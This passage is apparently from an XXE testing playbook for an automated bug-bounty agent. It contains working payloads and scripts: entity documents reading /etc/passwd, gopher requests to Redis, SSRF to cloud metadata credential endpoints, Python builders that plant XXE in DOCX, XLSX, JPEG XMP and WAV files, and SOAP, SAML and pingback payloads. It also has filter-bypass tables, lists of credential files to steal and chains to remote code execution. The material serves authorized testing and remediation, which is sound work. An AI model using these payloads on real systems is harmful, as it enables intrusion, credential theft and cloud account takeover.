python3 - <<'PY'
exec(open('/tmp/obs_xxe.py').read())
ports = [21, 22, 80, 443, 445, 2375, 6379, 8080, 9200]
def entity_doc(port):
    return doc("<name>&x;</name>",
               doctype='<!DOCTYPE r [<!ENTITY x SYSTEM "http://127.0.0.1:%d/">]>' % port)
for port in ports:
    med, q1, samples = timed(lambda p=port: probe("/api/import", entity_doc(p)), n=30)
    print(port, "median_ms", med, "bottom_quartile_ms", q1)
PY
```

```bash
# gopher reaches Redis and other raw-TCP services on Linux, libcurl and older PHP stacks
python3 - <<'PY'
exec(open('/tmp/obs_xxe.py').read())
entity = "gopher://127.0.0.1:6379/_SET%20xxe_probe%20obsidra%0D%0A"
body = doc("<name>&x;</name>", doctype='<!DOCTYPE r [<!ENTITY x SYSTEM "%s">]>' % entity)
print(fmt(probe("/api/import", body)))
PY
```

Escalation targets, in priority order:

1. Cloud metadata: `http://169.254.169.254/latest/meta-data/iam/security-credentials/` on AWS,
   `http://metadata.google.internal/computeMetadata/v1/` on GCP, and
   `http://169.254.169.254/metadata/identity/oauth2/token` on Azure.
2. Co-located admin services: Apache Axis AdminService on localhost (the PeopleSoft XXE to SSRF to
   Axis service deployment to RCE chain), Solr admin, JMX, Elasticsearch.
3. Internal APIs: Docker API `http://127.0.0.1:2375/version`, kubelet
   `http://127.0.0.1:10255/pods`, Redis through `gopher://`.
4. Port scanning: vary the port in the entity URL and measure response time or error class.
5. Schema-location SSRF: `xsi:schemaLocation` fires even when DOCTYPE is blocked.

Rules for this test:

- Aim at co-located admin services before external hosts: the localhost bypass is the highest-value
  escalation and the least filtered path.
- The timing signal is often inverted: a closed port can take longer than an open one, so calibrate
  the direction with a known-open and a known-closed port first.
- XXE port scanning produces random delays on some targets; do not read signal into noise, and use
  the bottom quartile of at least 30 samples per port.
- Internal-host blacklists fall to DNS: `localtest.me`, `127.0.0.1.nip.io` and `sslip.io` resolve to
  loopback from the target.
- Inspect what arrives at your listener: an internal service that forwards its own credentials is a
  bigger finding than a port map, and a 403 versus 500 difference distinguishes filtered from
  reached.

## Test 10: XXE via file upload

Formats with embedded XML that parsers process server-side:

| Format | XXE location | Injection method | Case |
|---|---|---|---|
| SVG | Root element or `<metadata>` | Inline DTD plus entity in `<text>` or `xlink:href` | Shopify SVG SSRF |
| DOCX | `word/document.xml` or `_rels/.rels` | Unzip, inject DTD, repackage the ZIP | DoD exchange XXE |
| XLSX | `xl/sharedStrings.xml` or `xl/workbook.xml` | Unzip, inject DTD, repackage the ZIP | HR and finance portals |
| PPTX | `ppt/presentation.xml` | Same unzip, inject and repackage pattern | Office upload processors |
| ODT and ODS | `content.xml` | LibreOffice and OpenOffice XML internals | Weblate XLF |
| JPEG and PNG XMP | XMP metadata section | exiftool `-XMP-dc:Description`, or the python3 writer below | Informatica avatar XXE |
| WAV iXML | iXML metadata chunk | Embedded XML in the binary audio container | WordPress PHP8 XXE |
| XLIFF and XLF | Root `<xliff>` element | Standard XML injection in translation files | Weblate |
| PDF XMP | XMP metadata stream | Hex-edit the XMP section or use exiftool | PDF generators parsing metadata |
| RSS and Atom | Feed XML body | External DTD in the feed document | Feed aggregators, SEO crawlers |
| Sitemap XML | `<urlset>` element | DTD in a sitemap served to web crawlers | Semrush, Elastic Enterprise Search |
| GPX and KML | Root element | Geolocation XML formats with entity support | Map and GPS data importers |

```bash
# SVG: filename .png with an SVG content type bypasses extension validators while the renderer
# still parses the SVG (the Shopify technique)
cat > /tmp/evil.svg <<'SVG'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="100">
  <text x="10" y="20">&xxe;</text>
  <image xlink:href="http://<token>.<host_hint>/svg" width="1" height="1"/>
</svg>
SVG
curl -sS -o /dev/null -w 'svg upload status=%{http_code}\n' \
  -F 'file=@/tmp/evil.svg;type=image/svg+xml;filename=avatar.png' "$T/api/avatar"
curl -sS -o /tmp/svg.render.out -w 'render status=%{http_code} len=%{size_download}\n' \
  "$T/api/avatar/<id>/render"
```

```bash
# OOXML and ODF: unzip, inject a DOCTYPE and an entity reference, repackage. Adjust the element
# names to the document; the DTD line is the part that matters.
python3 - <<'PY'
import zipfile
def inject(src, dst, member, root_tag):
    with zipfile.ZipFile(src) as zin, zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            data = zin.read(item.filename)
            if item.filename == member:
                text = data.decode("utf-8")
                if "<!DOCTYPE" not in text:
                    dtd = '<!DOCTYPE %s [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>' % root_tag
                    text = text.replace("<" + root_tag, dtd + "<" + root_tag, 1)
                    # append a probe element with the entity as its text content
                    text = text.replace("</" + root_tag + ">",
                                        "<probe>&xxe;</probe></" + root_tag + ">", 1)
                data = text.encode("utf-8")
            zout.writestr(item, data)
inject("/tmp/base.docx", "/tmp/evil.docx", "word/document.xml", "w:document")
inject("/tmp/base.xlsx", "/tmp/evil.xlsx", "xl/sharedStrings.xml", "sst")
inject("/tmp/base.odt", "/tmp/evil.odt", "content.xml", "office:document-content")
print("built docx, xlsx, odt")
PY
curl -sS -o /dev/null -w 'docx upload status=%{http_code}\n' \
  -F 'file=@/tmp/evil.docx;type=application/vnd.openxmlformats-officedocument.wordprocessingml.document' \
  "$T/api/import"
curl -sS -o /tmp/docx.preview.out -w 'preview status=%{http_code} len=%{size_download}\n' \
  "$T/api/documents/<id>/preview"
```

```bash
# JPEG XMP: APP1 segment with an XMP packet that carries the DTD and the entity
python3 - <<'PY'
xmp = ('<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>'
       '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
       '<x:xmpmeta xmlns:x="adobe:ns:meta/">'
       '<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
       '<rdf:Description rdf:about="" xmlns:dc="http://purl.org/dc/elements/1.1/">'
       '<dc:description><rdf:Alt><rdf:li xml:lang="x-default">&xxe;</rdf:li></rdf:Alt>'
       '</dc:description></rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>')
payload = b'http://ns.adobe.com/xap/1.0/\x00' + xmp.encode()
seg = b'\xff\xe1' + (len(payload) + 2).to_bytes(2, 'big') + payload
raw = open('/tmp/base.jpg', 'rb').read()
open('/tmp/evil.jpg', 'wb').write(b'\xff\xd8' + seg + raw[2:])
print("built evil.jpg")
PY
curl -sS -o /dev/null -w 'jpeg upload status=%{http_code}\n' \
  -F 'file=@/tmp/evil.jpg;type=image/jpeg' "$T/api/avatar"
# operator-install alternative: apt-get install libimage-exiftool-perl, then
# exiftool -XMP-dc:Description='PAYLOAD' image.jpg
```

```bash
# WAV iXML chunk built with the standard library
python3 - <<'PY'
import struct
def chunk(cid, data):
    pad = b'\x00' if len(data) % 2 else b''
    return cid + struct.pack('<I', len(data)) + data + pad
xml = ('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
       '<BWFXML><PROJECT>&xxe;</PROJECT></BWFXML>')
body = chunk(b'iXML', xml.encode())
open('/tmp/evil.wav', 'wb').write(b'RIFF' + struct.pack('<I', 4 + len(body)) + b'WAVE' + body)
PY
curl -sS -o /dev/null -w 'wav upload status=%{http_code}\n' \
  -F 'file=@/tmp/evil.wav;type=audio/wav' "$T/api/audio"
```

```bash
# crawler and sitemap vector: the crawler fetches and parses a sitemap referenced in robots.txt
cat > /tmp/robots.txt <<'TXT'
User-agent: *
Allow: /
Sitemap: http://<token>.<host_hint>/sitemap.xml
TXT
cat > /tmp/sitemap.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE urlset [<!ENTITY x SYSTEM "http://<token>.<host_hint>/sitemap-hit">]>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
  <url><loc>http://example.com/&x;</loc></url>
</urlset>
XML
# serve both from an operator-exposed host, submit the URL to the crawler or SEO importer
python3 -m http.server 8080 --directory /tmp
```

Rules for this test:

- Repackage containers rather than uploading raw XML: many applications parse SVG, OOXML and XMP
  implicitly while rejecting XML at the door.
- Server-side processing pipelines differ: the thumbnail or preview converter may use a different
  parser than the scanner that accepted the file. Test both and note the parity gap.
- XMP processing is a real consumer: a resize or thumbnail pipeline parses the metadata even when
  the image itself is never rendered.
- A library shipped insecure scales: when the finding is a library default (Apache POI, libxml2,
  a common XML parser), every consumer is vulnerable until it explicitly hardens, so one
  library-default audit result covers every deployment that has not.

## Test 11: Special contexts and the long tail

### SOAP

```bash
cat > /tmp/soap.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE soap:Envelope [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <d>&xxe;</d>
  </soap:Body>
</soap:Envelope>
XML
curl -sS -o /tmp/soap.out -w 'soap status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/soap.xml -H 'Content-Type: text/xml' -H 'SOAPAction: ""' "$T/ws/service.asmx"
curl -sS -o /tmp/wsdl.out -w 'wsdl status=%{http_code} len=%{size_download}\n' "$T/ws/service.asmx?wsdl"
grep -oE '<soap:operation soapAction="[^"]*"' /tmp/wsdl.out | head -5
```

SOAP services on enterprise stacks (BizTalk, WebLogic, WCF) often use default-insecure parsers.
Check `?wsdl` to discover the operations and the expected envelope shape, then put the entity in a
field that the operation echoes or validates. Some legacy stacks accept an entity declaration
nested inside the body, which is not well-formed XML and is itself a parser-differential signal.

### SAML

```bash
# DTD probe on the ACS endpoint: the parser usually runs before signature verification
cat > /tmp/saml.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE samlp:AuthnRequest [<!ENTITY xxe SYSTEM "http://<token>.<host_hint>/saml">]>
<samlp:AuthnRequest xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="probe">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">&xxe;</saml:Issuer>
</samlp:AuthnRequest>
XML
curl -sS -o /tmp/saml.out -w 'saml status=%{http_code} len=%{size_download}\n' \
  --data-urlencode 'SAMLRequest@/tmp/saml.xml' "$T/saml/acs"
```

SAML assertions are XML-signed, but the parser runs before signature verification on many stacks.
Also look for unauthenticated `addSamlProvider`-style methods that create a SAML provider with no
certificate, which bypasses signature verification entirely (the Rocket.Chat case). Test both the
ACS path (`/saml/acs`) and the callback path (`/auth/saml/callback`) with the DTD probe. Generalise the probe to every signed or
structured auth payload whose parser runs before the signature check: SAML, JWT-JWS, Apple app
receipts, Android SafetyNet attestations.

### XML-RPC

WordPress `xmlrpc.php` provides `pingback.ping` (SSRF, the server fetches an attacker URL) and
`system.multicall` (auth brute-force amplification, many attempts in one request, bypassing
per-request rate limits). The Ruby `xmlrpc` gem had insecure deserialization through the
`___class___` field allowing arbitrary class instantiation and RCE.

```bash
cat > /tmp/pingback.xml <<'XML'
<?xml version="1.0"?>
<methodCall><methodName>pingback.ping</methodName><params>
<param><value><string>http://<token>.<host_hint>/pingback</string></value></param>
<param><value><string>http://target.example/post/1</string></value></param>
</params></methodCall>
XML
curl -sS -o /tmp/pingback.out -w 'pingback status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/pingback.xml -H 'Content-Type: text/xml' "$T/xmlrpc.php"
```

### SVG in renderers

SVG elements that trigger fetches: `<image xlink:href>`, `<use href>`, `<feImage href>`,
`<foreignObject>`, CSS `url()` inside `<style>`, and `@import` in `<style>`. Server-side
SVG-to-PNG or SVG-to-PDF renderers (ImageMagick, librsvg, Inkscape) process these. A two-`<image>`
chain is a file-existence oracle: the first points at a local file, the second at your server, and
the second only fires when the first resolves to a valid image.

### Web crawlers and sitemap parsers

Web crawlers fetch and parse XML sitemaps by design. Serve a malicious `sitemap.xml` referenced in
`robots.txt`; the crawler's parser resolves the external entity and exfiltrates server files. The
same pattern applies to feed importers and SEO tooling.

### PKI and certificate endpoints

On enterprise and government targets, enumerate subdomains for `/ca/`, `/pki/`, `/agent/` and
`/certsrv/`. Certificate enrollment services accept XML and typically run default-insecure Java or
MSXML parsers. The same holds for WS-Trust, WS-Security and OCSP or CRL XML responses.

### Supply chain

IDE plugins and build tools parse project XML on open without disabling entities: `pom.xml`,
`.csproj`, `appengine-web.xml`, workspace files. A malicious repository is the delivery channel, and
the developer workstation is the target. Confirm by opening the project in the IDE and watching the
collaborator, and report the plugin or tool, not the repository only.

### JSON-only endpoints and document utilities

Endpoints documented as JSON-only frequently still accept `Content-Type: application/xml` or
`text/xml` and silently parse it, especially behind document, import and spell-check features.
Re-run the probe matrix against them before concluding the consumer does not exist.

### Remediation and retest

Fixes commonly block one mechanism while leaving others open. After any remediation, re-test the
whole matrix: use parameter entities in an external DTD if general entities are blocked, XInclude if
DOCTYPE is blocked, and schema location if both are blocked. One missed path (the upload handler, the
background worker, the metadata extractor, the spell-checker, the SAML processor) reintroduces the
full attack surface.

## Defense-bypass pairs

| Defense | Bypass | Technique |
|---|---|---|
| DOCTYPE blocked | XInclude injection | `<xi:include href="file:///etc/passwd" parse="text"/>` (DoD XInclude case) |
| General entities blocked | Parameter entities in an external DTD | `<!ENTITY % p SYSTEM "http://atk/evil.dtd"> %p;` (DuckDuckGo case) |
| `file://` protocol blocked | `netdoc://` on Java, `php://filter` on PHP | Parser-specific protocol aliases |
| Content-Type validation | Filename and Content-Type mismatch | Upload a `.png` filename with an `image/svg+xml` content type (Shopify case) |
| WAF inspects the XML body | UTF-16 BOM and encoding | UTF-16 declaration with UTF-16 bytes |
| WAF blocks `<!ENTITY` | UTF-7 encoding | UTF-7 declaration and entity in UTF-7 |
| Entity expansion disabled | XSLT `document()` | `<xsl:copy-of select="document('file:///etc/passwd')"/>` |
| Inline DTD blocked | External DTD through a `SYSTEM` URL | The DTD on your server declares all entities |
| `xsi:schemaLocation` blocked | `xsi:noNamespaceSchemaLocation` | Alternative attribute with the same outbound effect |
| XML rejected entirely | Embed in a binary format | XMP, iXML and DOCX XML (Informatica and WordPress cases) |

## High-value file targets

| OS or target | File | Why |
|---|---|---|
| Linux | `/etc/passwd` | Confirms file read and enumerates users |
| Linux | `/etc/hostname`, `/proc/self/environ` | Hostname for DNS exfil, environment variables for secrets |
| Linux | `/home/*/.ssh/id_rsa` | SSH private keys |
| Linux | `/proc/self/cwd/app/.env` | Application secrets |
| Windows | `C:\Windows\win.ini` | Confirms file read |
| Windows | `\\attacker\share\probe` | NTLM hash leak through SMB auto-authentication |
| Java | `WEB-INF/web.xml`, `META-INF/context.xml` | Application config, database credentials, JNDI references |
| PHP | `wp-config.php`, `.env` | Database credentials and authentication keys |
| Cloud | `~/.aws/credentials`, `~/.config/gcloud/credentials.db` | Cloud provider secrets |

Read the minimum that proves the claim: a path and one line for the parser, then the credential or
config file that matters. Never dump a customer database through an XXE read channel.

## Tooling and in-image fallbacks

The image carries `curl`, `python3`, `node`, `jq`, `unzip`, `gzip` and `rg`. XXE needs no exploit
framework: every payload above is plain XML, and the only operator conveniences are metadata tools,
office document creation and the collaborator.

| Tool | Operator install | In-image fallback |
|---|---|---|
| curl and python3 | Baked in the image | The whole procedure, including the probe harness |
| exiftool | `apt-get install libimage-exiftool-perl` | The python3 JPEG APP1 XMP writer and WAV iXML builder in Test 10 |
| Office suite to create a base document | Any office tool, or take an export from the target | python3 `zipfile` injects the DTD into an existing DOCX, XLSX or ODT |
| Burp Collaborator or interactsh | Operator install | `oob_create` and `oob_hits` |
| Burp Intruder or Turbo Intruder | Operator install | The python3 loops and 30-sample bottom-quartile timing in Test 9 |
| xmlstarlet or xmllint | `apt-get install libxml2-utils` | python3 `expat` to understand parse behaviour locally; never as evidence about the target |

Hosting the DTD is the one real infrastructure need: the target must fetch your document from a host
it can reach. The platform collaborator covers the receive side; the operator host runs
`python3 -m http.server` or a static upload for the DTD when the collaborator cannot serve files.

## Validation

1. Provide a minimal payload that proves parser capability: a DOCTYPE, XInclude, XSLT or
   schema-location document whose result cannot be explained by anything else.
2. Demonstrate controlled access with reproducible evidence: the exact file path or internal URL and
   the content or response that proves it was resolved.
3. Confirm blind channels with the collaborator and correlate the hit to the triggering request by
   token, timestamp and source address.
4. Show cross-channel consistency where possible: the same behaviour through the API and the upload
   or converter path, or through two different routes into the same parser.
5. Bound the impact: the exact files or data reached, or the internal targets proven, and the
   privileges they reveal. A parser error is not impact; a file is.
6. Keep a negative control: the same document without an entity, or with a benign internal entity,
   must not produce the same result.
7. Re-test the winning vector from a second endpoint after a fix, and state whether the fix covered
   the whole matrix or only the mechanism you used.
8. For cloud metadata, validate the credential with the `validating-credentials` skill and name what
   it authenticates to; an unvalidated token is not the impact.

## False positives

- A DOCTYPE accepted but entities not resolved and no transclusion reachable.
- Filters or sandboxes that emit the entity string literally with no file or network interaction.
- Mocks and stubs that simulate success without network or filesystem access.
- XML processed only client-side, in a browser or a desktop viewer, with no server-side parse.
- An OOB callback from a client-side fetch (browser or proxy), not from the server: check the source
  IP and the User-Agent of the hit.
- A parser error on malformed XML mistaken for XXE: an XML syntax error is not an entity resolution.
- A DOCTYPE echoed back with a 200 mistaken for entity expansion.
- Random port-scan delays on a target known to add noise: no signal unless it repeats and calibrates.
- A library version that disables entities by default read as "not vulnerable" without a probe: the
  default does not cover every consumer or every XInclude path.
- An internal fetch that came from your own machine through a test proxy rather than the target.

## Chain to impact

| Chain | Starting point | Escalation path | Real example |
|---|---|---|---|
| XXE to file read to credential theft | XML endpoint | Read `/etc/shadow`, `wp-config.php`, `.env` or SSH keys | Eclipse plugin XXE to developer SSH keys (Google case) |
| XXE to SSRF to cloud takeover | XML endpoint | Entity URL hits cloud metadata, IAM credentials, full account | Sitemap XXE on Elastic Cloud |
| XXE to SSRF to internal admin to RCE | PeopleSoft PSIGW | XXE, localhost Axis AdminService, deploy an RCE service (CVE-2017-3548) | DoD PeopleSoft case |
| XXE to SSRF to internal port scan | XML endpoint | Vary the port in the entity URL, measure timing or error differences | Shopify SVG to all 65535 ports reachable |
| Upload bypass to XXE | File upload | Bypass the filetype check, upload XML, the parser processes it | Starbucks upload bypass plus XXE |
| LFI to XXE to SSRF to RCE | LFI in PHP | Read source, find the deserialization sink, XXE, internal pickle RCE | Multi-stage chain |
| SVG XXE to stored XSS | SVG upload | SVG with `<script>` served as `image/svg+xml` on the same origin | Nextcloud SVG XSS |
| Dev-tooling XXE to supply chain | Malicious repository | Project XML parsed on IDE open | Google Cloud Tools Eclipse |

End impact is always one of: file disclosure that crosses a data boundary; credential material that
authenticates to a new system; internal service access that reaches a control plane; or code
execution through the transformed or rendered output. Chain to the end of that list before filing.

Corpus examples of the chain reaching the effect: `synack-005` maps internal ports and services from
an in-band XXE that started as a file read; `synack-020` turns a blind stored callback into arbitrary
file read plus directory enumeration when the retrieval parser is found; `vendor-032` chains an
authentication bypass to an admin-only XML parser for local file read.

## Evidence bar

A blind XXE finding is quarantined without a recorded callback. In captures that means:

- The document sent, pasted raw, and the response or callback it produced; the same pair for the
  negative control.
- For in-band file read: the exact path, the content excerpt and the response field where it
  appeared. For a directory listing, the path and the listing fragment.
- For OOB: the full token from `oob_create`, the DTD fetch hit and the exfil hit (both, in order),
  with `id`, `proto`, `remote_addr`, `host`, `path` or `headers` and `received_at`. A token that
  never fired is a fact, not evidence.
- For a second-order path: the write request, the stored blob, and the retrieval request with its
  reflected content, timestamped in order.
- For SSRF escalation: the internal response content in the artifact, not the callback alone; the
  callback proves the fetch, the body proves the read.
- For a timing port map: the port list, the sample count (at least 30), the bottom-quartile values
  and the known-open and known-closed calibration ports.
- The parser fingerprint: the error class or library name, and the encoding that reached it.
- A duplicate-safe chain statement: which file, credential or internal target was reached, and what
  an attacker gains from it.
- Negatives go to `record_fact` with the probe matrix, the payloads sent and `confidence` marked
  `inferred` unless the means were exhausted.

Rejected as evidence: one 200 with a DOCTYPE in it, one callback with no control request, a timing
sample measured once, a scanner version banner, a file path read from a client-side view, and any
claim that cannot be reproduced from the capture.

## Platform execution path

1. `chain-building` with `vulnclass="xxe"` for the chain skeleton and proof bar before spending
   the round.
2. `program_intel` with `action="scope"` to confirm the host and the XML sink are in scope and the
   class is payable; `action="detail"` for the payout table when severity is contested.
3. `traffic_search` with `host` and `body_contains` (`<soap:Envelope`, `<!DOCTYPE`, a field name from
   the XML body) to find the request that reached the parser; `traffic_get` with the row `id` for
   the raw pair, and `traffic_blob` with the `hash` when a large XML body was truncated. Reuse before
   re-sending.
4. `obsidra_test_account` with `action="plan"` then `action="register"` when the sink is authenticated
   (document upload, SAML flow, admin importer); two identities when the file read crosses a
   boundary.
5. `oob_create` with a `purpose` naming the sink and a short `ttl_minutes` for every blind probe; read
   `configured` first, embed `url` or `token.host_hint`, then `oob_hits` with `token`, `after_id` and
   `wait_seconds` (120 is usually enough) until the hit arrives or the budget is spent.
6. `record_fact` per probe row, one summarising fact per exploration: `summary` is the conclusion,
   `detail` carries the probe-matrix row, the document and the parser fingerprint, `evidence` is the
   one line with the observed response or hit, `confidence` is `observed` or `inferred`.
7. `report_finding` with `vulnclass`, a `name` that is a title (class plus endpoint or parameter,
   within 96 characters), `severity`, `summary`, `evidence` (the documents, hits and file excerpts),
   `description` (root cause: the parser feature left enabled), `impact` (the files, credentials or
   internal targets reached) and `remediation`.
8. `bind_finding_traffic` with the standalone `finding_id` from `report_finding` and `traffic_refs`
   roles `baseline`, `proof`, `verification` or `supporting`; then `get_finding_traffic` and
   `update_finding_report` with the version actually read.
9. `honeypot_check` before a long blind hunt on an unfamiliar host; `prove_goal` or `goal_met` only
   when a file or internal response is reached, not when the parser capability is confirmed.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-005` | The three escalation modes: in-band entity file read, OOB through an attacker-hosted DTD with nested parameter entities, and XXE-as-SSRF port mapping from timing. Keep the target path in the DTD, read the inverted timing direction, and treat a permissions-bound read as a permissions statement. |
| `synack-020` | Second-order stored XXE: a filter at one parse site does not protect the retrieval parse site; the write path stores HTML-encoded nested XML and the read path parses it. A blind callback is contact, the retrieval consumer is the impact, and port-scan delays can be noise. |
| `vendor-032` | An auth bypass exposes an admin XML parser and yields XXE and local file read; internal framework headers are treated as trusted, and admin features with XML, SVG or Office parsers are the second primitive. |
| `vendor-012` | Signed XML is parsed by a second parser before or independently of the signature check; know which element the consumer reads and which library it uses. The same reasoning applies to any signed structured payload. |
| `vendor-003` | Timing as an oracle: use the bottom quartile of at least 30 samples, amplify the delay with nested entities when the delta is too small, and re-check where a delay lives when a redacted response removes it. |
| `synack-025` | SSRF escalation discipline: inspect whose credential arrives at the listener, bypass localhost blacklists with DNS names such as `localtest.me`, and use a 403 versus 500 difference to distinguish filtered from reached. |
| `given-009` | DNS exfiltration mechanics: the output becomes the first label of the outbound name, a unique prefix per probe attributes the hit, randomized casing is DNS 0x20 encoding, and a DNS hit proves the interaction not the command output. |

## Summary

XXE is eliminated by hardening every parser: forbid DOCTYPE, disable external entity resolution,
disable XInclude, disable schema-location resolution, and disable network access for XML processors
and transformers across every code path. One missed path (upload handler, background worker, metadata
extractor, spell-checker, SAML processor) reintroduces the full attack surface, so remediation is
verified with the whole probe matrix, never with the one vector that was reported.
